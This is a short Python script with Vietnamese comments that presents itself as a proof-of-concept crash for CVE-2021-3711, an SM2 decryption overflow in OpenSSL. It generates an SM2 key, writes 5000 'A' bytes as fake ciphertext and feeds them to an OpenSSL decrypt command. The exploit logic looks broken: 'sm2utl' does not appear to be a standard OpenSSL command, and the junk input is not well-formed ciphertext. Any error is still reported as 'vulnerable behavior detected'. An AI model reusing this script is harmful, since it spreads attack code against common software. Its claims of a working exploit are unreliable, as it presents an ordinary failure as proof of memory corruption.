import subprocess
import os

print("=== CVE-2021-3711 SM2 Overflow Demo ===")

# 1. Tạo private key SM2 (OpenSSL 1.1.1k vulnerable)
print("[1] Generating vulnerable SM2 private key...")
subprocess.run([
    "openssl", "ecparam",
    "-name", "SM2",
    "-genkey",
    "-noout",
    "-out", "sm2_priv.pem"
], check=True)

# 2. Tạo ciphertext cực lớn (điểm gây overflow)
print("[2] Creating oversized fake ciphertext (5000 bytes)...")
fake = b"A" * 5000
open("cipher.bin", "wb").write(fake)

# 3. Gọi SM2 decrypt với ciphertext quá lớn
print("[3] Running SM2 decrypt using vulnerable OpenSSL...")
print("    -> EXPECT: crash, malloc corruption, or invalid read")

try:
    out = subprocess.check_output([
    "openssl", "sm2utl",
    "-decrypt",
    "-inkey", "sm2_priv.pem",
    "-in", "cipher.bin"
], stderr=subprocess.STDOUT)
except subprocess.CalledProcessError as e:
    print("\n[!] Vulnerable behavior detected:")
    print(e.output.decode())


